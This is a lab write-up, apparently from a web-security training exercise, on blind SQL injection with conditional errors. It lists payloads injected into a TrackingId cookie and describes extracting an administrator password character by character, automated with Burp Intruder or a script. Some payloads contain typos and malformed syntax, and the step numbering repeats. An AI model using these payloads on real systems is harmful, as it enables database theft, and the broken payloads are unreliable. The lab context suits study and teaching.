## Lab: 

- ** Vulnerability:** Blind SQLi with Conditional Errors
- **Payload:**
         - TrackingId=xyz' 
	 -  TrackingId=xyz''
	 -  TrackingId=xyz'|| (SELECT '')||'
	 -  TrackingId=xyz'|| (SELECT '' FROM dual)||'
	 -  TrackingId=xyz'|| (SELECT '' FROM not-a-real-table)||'
	 -  TrackingId=xyz'|| (SELECT '' FROM users WHERE ROWNUM = 1)||'
	 -  TrackingId=xyz'|| (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
	 -  TrackingId=xyz'|| (SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
	 -  TrackingId=xyz'|| (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username ='administrator')||'
	 -  TrackingId=xyz'|| (SELECT CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username ='administrator')||'
	 -  TrackingId=xyz'|| (SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CAR(1/0) ELSE '' END FROM users WHERE username ='administrator')||'
- **What i did:**
  - Step 1: Verify that an error message is received by appending a single quotation mark to;
    - TrackingId=xyz'  → Error message received (true)
    - TrackingId=xyz'' → Error meassge disappears (false)
    - By adding a second quotation mark, you "close" the syntax loop, which fixes the broken code and makes the error message disappear.
  - Step 2: Confirm if the server is intepreting the inection as a SQL query(i.e That the error is a SQL syntax error as opposed to any kind of error
    - TrackingId=xyz'||(SELECT '')||'          → The query appears to be invalid, maybe due to the database type
    - TrackingId=xyz'||(SELECT '' FROM dual)||'   → Valid. 
      - This indicate the target is probably using an Oracle database, Which requeries all [SELECT] statements to explicitly specify a table name. 
      - NB: dual is a dummy table that comes with Oracle databases    
  - Step 3: Verify that the [users] table exists
    - TrackingId=xyz'||(SELECT '' FROM users WHERE ROWNUM = 1)||' → No error is returned, you can infer that the table exists
    - NB: [WHERE ROWNUM = 1] condition is important here to prevent the query from returning more than one row, which would break our concatenation.

  - Step 4: Exploiting the database behaviour to test conditions
    -  TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'  → Contains a divide-by-zero, which causes and the condition is true which causes error message appeared 
    -  TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||' →Condition is false,  error message disappeared
    -  This demonstrate that you can trigger an error conditionally on the truth of a specific condition. The [CASE] statement test a condition and 
     -  evaluates to one expression(THEN part) if the condition is true, and another expression(ELSE part) if the condition is false.

  - Steo 5: Using the behaviour to test whether specific entries exist in a table
    - TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' FROM users WHERE username ='administrator')||' → Error is received which confirm that there is a user called administrator
    - NB: Remember to use WHERE ROWNUM = 1 to avoid row errors

  - Step 6: Determining The length of the password
   - TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username ='administrator')||' → Error received. This condition should be true confirming
    - that the password is greater than 1 character in length.
   - Send a series of follow up values to test different password lengths(i.e LENGTH(password)>18 or LENGTH(password)=20

  - Step 4: Extract each character
   - TrackingId=xyz'||(SELECT CASE THEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username ='administrator)|| '
   - Change position (1,2,3...) and character (a-z,0-9) until a 500 Internal Server Error appears. That character is correct.
  - Step 5: Automation:
   - Manual extraction is too slow. So i use Burpe Intruder(one position at a time, Simple list a-z+0-9, grep for "Internal Server Error") or write a Python requests script to automate all 720 combinations.
  - Step 6: Binary search optimization:
   - Instead of testing equality for each character, use > comparisons to narrow down the value faster. Test >'m' if true, character is in second half of alphabet. Halves the number of requests needed. This is
   - particularly usefull when determining the length of the password 

- **Key concept:** When an application does not output SQL data or change its visual state on query results, you can still extract data by forcing the database to trigger a runtime error(like a math error or
   - invalid cast) based on a true/false condition
- **Real World:** Modern firewalls and applications often suppress generic database error messages, but they still return different HTTP status code (like 500 Internal Server Error) when a backend query crashes.
   - Attackers leverage this subtle difference to systematically extract full corporate databases character-by-character over a web application
